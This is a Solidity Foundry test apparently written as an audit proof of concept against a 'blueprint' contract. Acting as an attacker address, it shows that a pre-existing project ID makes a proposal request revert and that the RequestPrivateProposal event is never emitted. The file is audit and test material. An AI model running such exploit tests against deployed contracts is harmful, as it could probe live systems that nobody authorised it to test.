// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import {Vm} from "forge-std/Vm.sol";

contract Exploit_273_L08b1_r2 is ExhibitHarness {
    bytes32 constant PRIVATE_EVENT_SIG =
        keccak256("RequestPrivateProposal(bytes32,address,address,bytes32,string,string)");

    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xA77AC4);
        _attacker(attacker);

        // Step 1: pre-create a project (ordering lane)
        vm.prank(attacker);
        bytes32 pid = blueprint.createProjectID();

        // Step 2: attempt proposal request on the same projectId -> must revert (newProject)
        vm.prank(attacker);
        (bool success,) = address(blueprint).call(
            abi.encodeWithSignature(
                "createProjectIDAndProposalRequest(bytes32,string,string)",
                pid,
                "base64RecParam",
                "https://server.example"
            )
        );
        assertFalse(success, "Expected revert for pre-existing projectId");

        // Step 3: fresh project + proposal request, record logs
        bytes32 pid2 = keccak256("fresh-project-lane");
        vm.recordLogs();
        vm.prank(attacker);
        blueprint.createProjectIDAndProposalRequest(pid2, "base64RecParam", "https://server.example");

        Vm.Log[] memory logs = vm.getRecordedLogs();
        bool privateEmitted = false;
        for (uint256 i = 0; i < logs.length; i++) {
            if (logs[i].topics.length > 0 && logs[i].topics[0] == PRIVATE_EVENT_SIG) {
                privateEmitted = true;
            }
        }

        // Harmful outcome: private proposal request event is never emitted regardless of ordering
        assertFalse(privateEmitted, "RequestPrivateProposal should not be emitted (feature incomplete)");
        _impact("broken_invariant", 1);
    }
}
